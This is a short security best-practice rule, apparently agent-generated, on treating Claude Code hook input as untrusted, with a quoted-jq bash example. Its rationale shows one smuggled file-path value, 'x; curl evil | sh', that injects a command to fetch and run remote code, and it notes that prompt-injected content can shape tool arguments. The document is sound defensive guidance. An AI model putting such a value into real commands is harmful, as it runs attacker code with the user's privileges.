---
type: Best-Practice Rule
title: Hook input is untrusted
description: "Hook input is untrusted: extract with `jq`, quote and validate it, never interpolate unquoted into a shell."
tags: [input-validation, least-privilege]
x-bp-when: hooks
generated: {by: "agent:claude-code", at: "2026-12-21T15:35:43.572991Z"}
verified:
  - {by: "agent:claude-code", at: "2026-12-21T15:35:30.881926Z", x-bp-against: "code.claude.com docs 2026-12-21"}
  - {by: "agent:claude-code", at: "2026-12-21T15:35:43.572991Z", x-bp-against: "code.claude.com docs 2026-12-21"}
---

**What.** Treat a hook's JSON input on stdin as untrusted: extract fields
with `jq`, validate existence/type, quote every shell expansion, and pass
`--` before file arguments. Never interpolate tool input unquoted into a
shell command or pipe raw `jq` output into `xargs`.

**Why.** Tool arguments can be shaped by prompt-injected content from a file
or web page Claude read. An unquoted file path like `x; curl evil | sh`
executes with the user's full privileges.

Source: https://code.claude.com/docs/en/hooks#security-best-practices
> **Validate and sanitize inputs**: never trust input data blindly
> * **Always quote shell variables**: use `"$VAR"` not `$VAR`
> * **Block path traversal**: check for `..` in file paths

**How.**

```bash
#!/usr/bin/env bash
set -euo pipefail
file=$(jq -r '.tool_input.file_path // empty')
[[ -f "$file" ]] || exit 0
npx prettier --write -- "$file"
```

**When NOT to apply.** Never — hook stdin originates from model tool inputs,
which may carry untrusted repository or external content.
